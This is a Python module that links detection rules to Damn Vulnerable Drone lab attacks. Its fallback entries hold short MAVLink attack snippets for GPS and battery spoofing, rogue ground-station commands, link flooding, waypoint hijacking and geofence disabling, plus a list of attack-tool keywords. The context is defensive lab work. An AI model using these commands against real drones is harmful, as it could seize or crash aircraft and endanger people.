"""
Damn Vulnerable Drone (DVD) Official Attack Vector & Solution Loader.
Maps each AeroShield rule (R001-R014) to its official DVD attack YAML
walkthrough and Python/CLI solution script under Damn-Vulnerable-Drone.
"""

from functools import lru_cache
from pathlib import Path
import re
from typing import Dict, List


DVD_ATTACKS_DIR = Path(
    "/workspaces/Damn-Vulnerable-Drone/simulator/mgmt/templates/pages/attacks"
)

DVD_VECTOR_MAP: Dict[str, dict] = {
    "dvd-gps-spoof-jump": {
        "dvd_doc": "tampering/gps-spoofing.yaml",
        "dvd_title": "GPS Spoofing",
        "fallback_summary": "Spoof GPS_RAW_INT and GLOBAL_POSITION_INT coordinates (47.35661, 8.546193) + SITL GPS glitch.",
        "fallback_script": (
            "gps_raw_int = mav.gps_raw_int_encode(time_usec=int(time.time()*1e6), fix_type=3, "
            "lat=473566100, lon=854619300, alt=1500, eph=100, epv=100, vel=500, cog=0, satellites_visible=10)\n"
            "global_position_int = mav.global_position_int_encode(..., lat=473566100, lon=854619300, ...)"
        ),
    },
    "dvd-velocity-spoof": {
        "dvd_doc": "tampering/vfr-hud-spoofing.yaml",
        "dvd_title": "VFR HUD & Velocity Spoofing",
        "fallback_summary": "Inject impossible horizontal airspeed/groundspeed via VFR_HUD & GLOBAL_POSITION_INT + GUIDED sprint.",
        "fallback_script": (
            "vfr_hud = mav.vfr_hud_encode(airspeed=50.5, groundspeed=50.5, heading=90, throttle=85, alt=50.0, climb=0.0)\n"
            "global_position_int = mav.global_position_int_encode(..., vx=4200, vy=2800, vz=0, hdg=9000)"
        ),
    },
    "dvd-climb-spoof": {
        "dvd_doc": "tampering/alttitude-spoofing.yaml",
        "dvd_title": "Attitude / Climb Rate Spoofing",
        "fallback_summary": "Command vertical climb surge (-18 m/s NED) & inject abnormal vz=-2600 cm/s climb telemetry.",
        "fallback_script": (
            "master.mav.set_position_target_local_ned_send(0, 1, 1, MAV_FRAME_LOCAL_NED, 0b0000111111000111, 0,0,0, 0,0,-18.0, 0,0,0, 0,0)\n"
            "global_position_int = mav.global_position_int_encode(..., vx=0, vy=0, vz=-2600, hdg=0)"
        ),
    },
    "dvd-rogue-node": {
        "dvd_doc": "injection/ground-control-station-hijacking.yaml",
        "dvd_title": "Ground Control Station Spoofing (Rogue SysID)",
        "fallback_summary": "Inject unauthorized MAVLink commands/heartbeats from rogue GCS SysID 99 (CompID 190) + BRAKE override.",
        "fallback_script": (
            "rogue_mav = mavutil.mavlink.MAVLink(None)\nrogue_mav.srcSystem = 99; rogue_mav.srcComponent = 190\n"
            "pkt = rogue_mav.heartbeat_encode(MAV_TYPE_GCS, MAV_AUTOPILOT_INVALID, 0, 0, 4).pack(rogue_mav)"
        ),
    },
    "dvd-mavlink-flood": {
        "dvd_doc": "dos/communication-link-flooding.yaml",
        "dvd_title": "Communication Link Flooding (DoS)",
        "fallback_summary": "Flood MAVLink telemetry stream > 100 Hz with high-rate ATTITUDE frames from simulator host.",
        "fallback_script": (
            "pkt = mav.attitude_encode(time_boot_ms=..., roll=0.01, pitch=0.01, yaw=0.0, ...).pack(mav)\n"
            "# Burst 135 packets over UDP :14550 at ~1000 Hz"
        ),
    },
    "dvd-mode-injection": {
        "dvd_doc": "injection/flight-mode-injection.yaml",
        "dvd_title": "Flight Mode Injection",
        "fallback_summary": "Override flight modes via MAVLink SET_MODE sequence (GUIDED -> RTL -> LAND -> GUIDED).",
        "fallback_script": (
            "for mode in (COPTER_MODE_GUIDED, COPTER_MODE_RTL, COPTER_MODE_LAND, COPTER_MODE_GUIDED):\n"
            "    master.mav.set_mode_send(1, MAV_MODE_FLAG_CUSTOM_MODE_ENABLED, mode)"
        ),
    },
    "dvd-battery-spoof": {
        "dvd_doc": "tampering/battery-spoofing.yaml",
        "dvd_title": "Battery Spoofing",
        "fallback_summary": "Spoof BATTERY_STATUS dead LiPo cells (3000mV, 0%) & SYS_STATUS 6200mV + SITL SIM_BATT_VOLTAGE=6.2V.",
        "fallback_script": (
            "battery_status = mav.battery_status_encode(id=0, ..., voltages=[3000,3000,3000,0,0,0,0,0,0,0], battery_remaining=0)\n"
            "master.mav.param_set_send(1, 1, b'SIM_BATT_VOLTAGE', 6.2, MAV_PARAM_TYPE_REAL32)"
        ),
    },
    "dvd-rth-override": {
        "dvd_doc": "injection/return-to-home-override.yaml",
        "dvd_title": "Change Return to Home Point (CMD 179)",
        "fallback_summary": "Send MAV_CMD_DO_SET_HOME (179) shifting rally home point off-site and trigger COPTER_MODE_RTL.",
        "fallback_script": (
            "master.mav.command_long_send(1, 1, MAV_CMD_DO_SET_HOME, 0, 0, 0, 0, 0, new_lat, new_lon, 584.0)\n"
            "master.mav.set_mode_send(1, MAV_MODE_FLAG_CUSTOM_MODE_ENABLED, COPTER_MODE_RTL)"
        ),
    },
    "dvd-cyber-physical-spoof": {
        "dvd_doc": "dos/gps-offset-glitching.yaml",
        "dvd_title": "GPS Offset Glitching & Cyber-Physical Disagreement",
        "fallback_summary": "Inject SITL GPS glitch + high position shift with flat IMU/low velocity report (>10 m/s disagreement).",
        "fallback_script": (
            "master.mav.param_set_send(1, 1, b'SIM_GPS_GLITCH_X', 0.0012, MAV_PARAM_TYPE_REAL32)\n"
            "# Send flat ATTITUDE + rapid lat step with mismatched vx=150 cm/s"
        ),
    },
    "dvd-clock-replay": {
        "dvd_doc": "exfiltration/ros2-topic-replay.yaml",
        "dvd_title": "Stale Telemetry / Source Clock Replay",
        "fallback_summary": "Replay out-of-order GLOBAL_POSITION_INT frames causing time_boot_ms regression (100 -> 50 ms).",
        "fallback_script": (
            "pkt1 = mav.global_position_int_encode(time_boot_ms=100, lat=lat, lon=lon, ...).pack(mav)\n"
            "pkt2 = mav.global_position_int_encode(time_boot_ms=50, lat=lat, lon=lon, ...).pack(mav)"
        ),
    },
    "dvd-gps-jamming": {
        "dvd_doc": "tampering/satellite-spoofing.yaml",
        "dvd_title": "Satellite Spoofing / GNSS Jamming",
        "fallback_summary": "Force SITL SIM_GPS_DISABLE=1 & SIM_GPS_NUMSATS=2 and inject GPS_RAW_INT with 0 satellites / No Fix.",
        "fallback_script": (
            "master.mav.param_set_send(1, 1, b'SIM_GPS_DISABLE', 1.0, MAV_PARAM_TYPE_REAL32)\n"
            "gps = mav.gps_raw_int_encode(time_usec=..., fix_type=1, ..., satellites_visible=0)"
        ),
    },
    "dvd-dos-gap": {
        "dvd_doc": "injection/companion-computer-exploitation.yaml",
        "dvd_title": "Companion Telemetry Disruption (DoS Gap)",
        "fallback_summary": "Pause companion mavlink-routerd for >1.5s to induce GCS telemetry starvation before link recovery.",
        "fallback_script": (
            "docker exec companion-computer pkill -STOP mavlink-routerd\n"
            "sleep 1.6\n"
            "docker exec companion-computer pkill -CONT mavlink-routerd"
        ),
    },
    "dvd-mission-hijack": {
        "dvd_doc": "injection/waypoint-injection.yaml",
        "dvd_title": "Waypoint Injection & Route Hijack",
        "fallback_summary": "Execute MAVLink Mission Protocol handshake to upload unauthorized off-route waypoints & engage AUTO.",
        "fallback_script": (
            "master.mav.mission_count_send(1, 1, 3)\n"
            "# Reply to MISSION_REQUEST_INT with hijacked MISSION_ITEM_INT coordinates, then set COPTER_MODE_AUTO"
        ),
    },
    "dvd-param-tamper": {
        "dvd_doc": "dos/geofencing-attack.yaml",
        "dvd_title": "Geofencing / Critical Parameter Tampering",
        "fallback_summary": "Flip FENCE_ENABLE on flight controller via PARAM_SET (0 <-> 1) bypassing airspace safety fencing.",
        "fallback_script": (
            "master.mav.param_set_send(1, 1, b'FENCE_ENABLE', 1.0, MAV_PARAM_TYPE_REAL32)\n"
            "master.mav.param_set_send(1, 1, b'FENCE_ALT_MAX', 500.0, MAV_PARAM_TYPE_REAL32)"
        ),
    },
}


def _extract_code_block(yaml_path: Path) -> str:
    """Extract the actual Python/CLI exploit script block from a DVD attack YAML."""
    import yaml

    try:
        data = yaml.safe_load(yaml_path.read_text(encoding="utf-8")) or {}
    except Exception:
        return ""

    candidates: List[str] = []
    for sec in data.get("sections") or []:
        for step in sec.get("steps") or []:
            desc = str(step.get("description") or "")
            for b in re.findall(r"```([^\n`]*\n[\s\S]*?)```", desc):
                cleaned = b.strip()
                if len(cleaned) < 25:
                    continue
                low = cleaned.lower()
                # Skip prerequisite setup snippets (apt-get / pip install)
                if "apt-get install" in low or "pip install" in low or "pip3 install" in low:
                    continue
                candidates.append(cleaned)

    for c in candidates:
        if any(
            tok in c
            for tok in (
                "def ",
                "mavutil",
                "param_set",
                "command_long",
                "curl ",
                "aireplay",
                "mission_",
                "mode rtl",
                "ros2 bag play",
                "arpspoof",
                "ettercap",
            )
        ):
            return c
    return candidates[0] if candidates else ""


@lru_cache(maxsize=1)
def get_dvd_solution_metadata() -> Dict[str, dict]:
    """Return official DVD vector description and extracted solution snippet keyed by catalog attack id."""
    out: Dict[str, dict] = {}
    for atk_id, meta in DVD_VECTOR_MAP.items():
        rel_doc = meta["dvd_doc"]
        yaml_path = DVD_ATTACKS_DIR / rel_doc
        summary = meta["fallback_summary"]
        script = meta["fallback_script"]
        title = meta["dvd_title"]

        if yaml_path.exists():
            try:
                import yaml
                raw = yaml.safe_load(yaml_path.read_text(encoding="utf-8")) or {}
                if raw.get("title"):
                    title = str(raw["title"])
                if raw.get("description") and "under development" not in str(raw["description"]).lower():
                    summary = str(raw["description"]).strip()
                extracted = _extract_code_block(yaml_path)
                if extracted:
                    script = extracted
            except Exception:
                pass

        out[atk_id] = {
            "dvd_vector": rel_doc,
            "dvd_title": title,
            "dvd_summary": summary,
            "dvd_script": script,
        }
    return out
